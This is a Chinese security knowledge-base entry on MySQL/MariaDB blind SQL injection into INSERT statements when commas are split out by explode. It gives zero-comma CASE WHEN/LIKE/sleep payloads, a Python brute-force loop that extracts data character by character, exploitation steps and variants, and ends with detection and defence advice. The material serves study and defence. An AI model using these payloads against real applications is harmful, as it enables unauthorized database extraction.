---
id: web-generic-sqli-comma-forbidden-explode-case-when-like-cast-char-time-blind
title: 逗号被 explode 分隔禁止时的 INSERT 注入：CASE WHEN + LIKE 前缀比较 + sleep 时间盲注，cast(... as char) 嵌回字符串（免 IF/substring）
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-comma-free-explode-case-when-like-cast-char-time-blind
tags:
- web
- sqli
- mysql
- mariadb
- time-based-blind
- comma-bypass
- case-when
- like
- insert-injection
- blind
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1335
  verified_at: '2026-12-16T22:42:09+08:00'
  notes: 已对照原文全文与3张截图核对：explode(",") 切分使逗号不可用、CASE WHEN 替代 IF、LIKE 前缀替代 substring、cast(... as char) 包裹、sleep 时间盲注与脚本 time_taken>2 判据、长度 5（图03）与 abc demo、MariaDB 3.001s 实测均与原文截图一致；原文未给受影响版本，cve 为空成立；无作者/来源 URL/CTF 名称。
url: /docs/web/generic/sqli/web-generic-sqli-comma-forbidden-explode-case-when-like-cast-char-time-blind/
draft: false
kb_aliases:
- 逗号被禁止的 SQL 注入
- explode 逗号分割 注入
- 无逗号时间盲注
- CASE WHEN 替代 IF
- LIKE 替代 substring
- cast as char 盲注
- insert 注入 无逗号
- comma-less SQLi
---

## 一句话结论

当应用把参数按 `explode(",", $input)` 拆成多段再逐个拼进 INSERT 语句时，攻击者的 SQL 载荷里不能出现逗号（否则被拆碎报错）；此时用 `CASE WHEN (cond) THEN (sleep(1)) ELSE 2 END` 替代要逗号的 `IF()`、用 `LIKE 'prefix%'` 替代要逗号的 `substring(x,1,1)`，再把子查询包成 `cast((select CASE WHEN ...) as char)` 拼回 `xxx'-...-'` 的字符串差值位置，即可做基于时间的长/字符逐位盲注——响应耗时 > 约 2 秒即条件为真。

## 原理

- **根因**：应用先 `$urls = explode(",", $urls_input);` 再 `foreach($urls as $url){ mysql_query("insert into xxxxxx (url,method) values ('$url','method')") }`（原文示例）。逗号既是 SQL 语法分隔符又是业务分隔符，任何带逗号的 SQL 注入（`IF(cond,a,b)`、`substring(x,1,1)`、`substr`、`select 1,2` 等）都会被 explode 拆成多段、拼出破碎 SQL，注入失败。
- **替代 IF**：`IF(cond, a, b)` 需要两个逗号，换成标准 SQL 的 `CASE WHEN (cond) THEN (a) ELSE (b) END`——零逗号。
- **替代 substring**：`substring(x,1,1)='d'` 需要逗号，换成前缀匹配 `x LIKE 'prefix%'`——零逗号；`%` 在 URL/POST 表单中编码为 `%25`（原文 summary 载荷里写作 `'CHAR_TO_BRUTE_FORCE%25'`）。
- **嵌回字符串上下文**：原文尝试把 `'-(select CASE WHEN ... THEN sleep(4) ELSE 2 END)-'` 直接拼接过，但在目标上无效；最终采用 `xxx'-cast((select CASE WHEN ((MY_QUERY) like 'PREFIX%25') THEN (sleep(1)) ELSE 2 END) as char)-'` 这种形式：让带单引号的字符串 `'xxx'` 与 `cast(... as char)` 做减法再与空串 `''` 相连，把布尔条件变成 MySQL/MariaDB 对字符串做数值减（`'xxx'` 视作 0）时的合法表达式（原文未展开为何必须 cast，只说明直接形式不生效）。
- **时间盲注判定**：`CASE WHEN` 条件为真时执行 `sleep(1)`，响应被拖慢；条件为假时返回 2（无延迟）。原文脚本以 `time_taken > 2` 秒为真判据。MariaDB 实测：`select CASE WHEN ((select database()) like 'd%') THEN (sleep(3)) ELSE 2 END;` 条件为真耗时 3.001 秒。
- **背景（一般 INSERT 注入）**：`insert ... values ('$review','$email','$name')` 字符串闭合后可用 `' and extractvalue(0x0a,concat(0x0a,(select database()))) and '1` 报错、或 `jnk review',(select user()),'dummy name')-- -` 子查询落列，或 `'-(IF((substring(...))='d',sleep(5),0))-'` 时间盲注——这些载荷都含逗号，在 explode 场景全部不可用。

## 触发条件

- 参数进入原始 SQL 字符串拼接（无预编译），且 SQL 上下文允许子查询（INSERT 的 VALUES 字符串位置）。
- 应用在处理前按 `,` 切分该参数（explode/preg_split），使含逗号的 payload 失效。
- 数据库为 MySQL/MariaDB（`CASE WHEN`、`LIKE`、`sleep()`、`cast(... as char)` 语义成立），且能观测响应耗时。
- 有单引号闭合点（字符串型注入）；无回显/无报错也可。

## 利用步骤

1. 确认注入点与分割行为：向 `urls[]` 提交任意字符串，构造含逗号的测试值会被拆成多条 INSERT（可由报错/行为差异确认），故后续 payload 均不含 `,`。
2. 规范化 payload 模板：
   `jnkfooo'-cast((select CASE WHEN (COND) THEN (sleep(1)) ELSE 2 END) as char)-'`
   其中 `COND` 只能是零逗号表达式。
3. 取长度：用 `(select length((select database()))) = N` 作为 COND，N 从 1 起递增；响应 > 2 秒即长度 N（原文脚本 1..100 搜索，结果 `[+] Length of DB query output is : 5`）。
4. 逐字符爆破：`(select database()) like '已知前缀+c%'` 作为 COND，遍历字符集 `abcdefghijklmnopqrstuvwxyz0123456789.ABCDEFGHIJKLMNOPQRSTUVWXYZ_@-.`（原文脚本），命中则耗时 > 2 秒，拼出前缀；重复直到取完。
5. 换目标查询：把 `(select database())` 换成任意 `(select ...)`（表名、列名、数据），同一模板复用。

## PoC

```text
# 长度 oracle（含逗号被 explode 禁止，故全部零逗号）
jnkfooo'-cast((select CASE WHEN ((select length((select database())))=5) THEN (sleep(1)) ELSE 2 END) as char)-'

# 字符 oracle：前缀 like 判断，命中则 sleep
jnkfooo'-cast((select CASE WHEN ((select database()) like 'a%') THEN (sleep(1)) ELSE 2 END) as char)-'
```

```python
# 原文自动化脚本核心循环（requests POST）
data={"methods[]": "on-site",
      "urls[]": "jnkfooo'-cast((select CASE WHEN ("+query+" like '"+outp+char+"%') THEN (sleep(1)) ELSE 2 END) as char)-'"}
t0=time.time(); requests.post(url, headers=headers, data=data); dt=time.time()-t0
if dt > 2:   # 命中
    outp += char
```

原文演示输出节选（`python sql7.py '(select "abc")'`）：长度 3 → 依次命中的字符 a、b、c → `QUERY output : abc`。

## 变体与关联

- **同根因（逗号被过滤/分隔）的其它绕法**：SQLite 用 JOIN 子查询绕逗号（[[web-generic-sqli-sqlite-newline-join-comma-bypass]]）；登录框空格/逗号被过滤用 `mid(... from ... for ...)` + 括号代替空格（[[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]）；正则后缀盲注用 `GROUP_CONCAT(x SEPARATOR '@')` 免逗号（[[web-generic-sqli-regexp-suffix-blind-comma-or-space-filter-bypass]]）；数字型 `IN()` 逗号过滤用 `substr FROM FOR` + `ascii()`（[[web-generic-sqli-in-numeric-exp710-from-for-ascii-bypass]]）。
- **同类时间盲注**：`IF(...sleep...)` 被替换为 `CASE WHEN ... THEN sleep ELSE ... END` 属于通用 WAF/关键字过滤绕过（逗号是 `IF`/`substr` 语法必需，换成 CASE WHEN + LIKE 后无需任何逗号）。
- **变体**：`CASE WHEN ... THEN (sleep(1)) ELSE 2 END` 也可换成 `CASE WHEN ... THEN 1 ELSE (sleep(1)) END` 做反向判定；`LIKE` 可用 `REGEXP`/`RLIKE` 等零逗号比较；`cast(... as char)` 只是为了让表达式落入字符串运算上下文，可按目标上下文改用其它零逗号包装（如 `concat` 无逗号不可用，可用 `(select ...)` 直接落列，若列位允许）。
- **边界**：`CASE WHEN` 在 MySQL/MariaDB 可用；`%` 必须 URL 编码为 `%25` 否则被表单/URL 解析；依赖时间精度与 sleep 下限（原文阈值 2 秒）；若应用还会过滤 `like`/`case`/`sleep` 关键字，需再变形。

## 检测与防御

- **防御**：SQL 一律参数化/预编译，禁止字符串拼接；`explode` 分段的输入做严格白名单（URL/方法名格式校验）。
- **检测**：日志/请求体中出现不含逗号但含 `CASE WHEN`、`sleep(`、`cast(`、`like '...%'` 的畸形值；同一参数短时间内高频重复（逐字符爆破流量）；响应时间异常尖峰（> 2s 的周期性延迟）。
- **加固**：数据库账号最小权限；`sleep` 等函数禁用/审计；WAF 规则同时覆盖 `CASE WHEN`、`LIKE` 型时间盲注与逗号替代特征，而不仅盯着 `IF(`,`substring(`。
